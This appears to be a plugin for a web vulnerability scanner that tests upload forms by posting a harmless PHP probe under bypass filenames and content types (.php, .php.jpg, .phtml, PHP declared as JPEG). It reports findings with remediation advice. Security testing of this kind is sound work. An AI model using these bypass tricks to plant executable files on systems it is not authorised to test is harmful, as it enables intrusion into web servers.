"""Upload filter bypass: extension and content-type tricks.

A plain text upload sets the reference. Each trick is compared against it, so a
form that rejects everything stays quiet instead of reporting four findings.

Runs only with ``--state-changing`` because every probe is a POST, and every
probe writes a file to the target.
"""

from __future__ import annotations

import secrets

from core import response_diff
from core.poc_api import PocContext, PocPlugin, Status
from core.plugin_api import Severity

PHP = "<?php echo 7*7; ?>"
TXT = "xhackguard probe"

# filename, content type, note
TRICKS = (
    ("xhg.php", "application/x-php", "PHP extension accepted"),
    ("xhg.php.jpg", "image/jpeg", "double extension"),
    ("xhg.phtml", "text/plain", "alternative PHP extension"),
    ("xhg.php", "image/jpeg", "PHP body declared as an image"),
)
MAX_TARGETS = 3


def _multipart(filename, content, content_type):
    boundary = "----xhackguard" + secrets.token_hex(8)
    lines = [
        "--" + boundary,
        f'Content-Disposition: form-data; name="file"; filename="{filename}"',
        "Content-Type: " + content_type,
        "",
        content,
        "--" + boundary + "--",
        "",
    ]
    return "\n".join(lines).encode("utf-8"), \
        "multipart/form-data; boundary=" + boundary


class UploadBypass(PocPlugin):
    id = "poc.upload"
    name = "Upload filter bypass"
    description = "Sends extension and content-type tricks to upload forms."
    version = "1.1.0"
    order = 89
    needs = ()

    def run(self, ctx: PocContext) -> None:
        if str(ctx.config.get("allow_state_changing")) != "True":
            return
        targets = [ctx.target]
        targets += [e.url for e in ctx.endpoints() if "upload" in e.url][:MAX_TARGETS]

        seen = set()
        for url in targets:
            if url in seen:
                continue
            seen.add(url)
            if self._probe(ctx, url):
                return

    @staticmethod
    def _named(res, filename: str) -> bool:
        """The response refers to the file we sent, or points at it."""
        stem = filename.split(".")[0].lower()
        body = (getattr(res, "text", "") or "").lower()
        if stem and stem in body:
            return True
        if filename.lower() in body:
            return True
        return bool(res.header("location"))

    def _probe(self, ctx, url) -> bool:
        base_body, base_type = _multipart("xhg.txt", TXT, "text/plain")
        baseline = ctx.http.request("POST", url, data=base_body,
                                    headers={"Content-Type": base_type})
        if baseline.blocked or baseline.error or baseline.status >= 400:
            return False

        for filename, content_type, note in TRICKS:
            body, ctype = _multipart(filename, PHP, content_type)
            res = ctx.http.request("POST", url, data=body,
                                   headers={"Content-Type": ctype})
            if res.blocked or res.error or res.status >= 400:
                continue
            diff = response_diff.compare(baseline, res, ctx.soft())
            if not diff.interesting:
                continue
            named = self._named(res, filename)
            strong = named or res.status != baseline.status
            ctx.emit(
                title=f"Upload accepted: {note} ({filename})",
                severity=Severity.MEDIUM,
                status=Status.LIKELY if strong else Status.OBSERVED,
                confidence="medium" if strong else "low",
                category="poc.upload", url=url, param="file", method="POST",
                evidence=ctx.evidence_block(res, res),
                description=f"{filename} as {content_type} changed the response "
                            f"compared with a plain text upload ({diff.describe()})."
                            + (" The response refers to the stored file."
                               if strong else
                               " The response does not refer to the file, so the "
                               "store location is unconfirmed."),
                impact="An accepted PHP file under the document root executes as "
                       "code; a double extension bypasses filters that only look "
                       "at the last one.",
                remediation="Allowlist extensions, check the real content type, "
                            "and rename the stored file; serve uploads from a "
                            "directory with execution disabled unless intended.",
                cwe="CWE-434", owasp="A04:2021", tags=["upload", "bypass"],
                artifacts=[ctx.artifact("upload-bypass.sh",
                                        ctx.curl("POST", url, {"Content-Type": ctype})
                                        + "\n", True)])
            return True
        return False
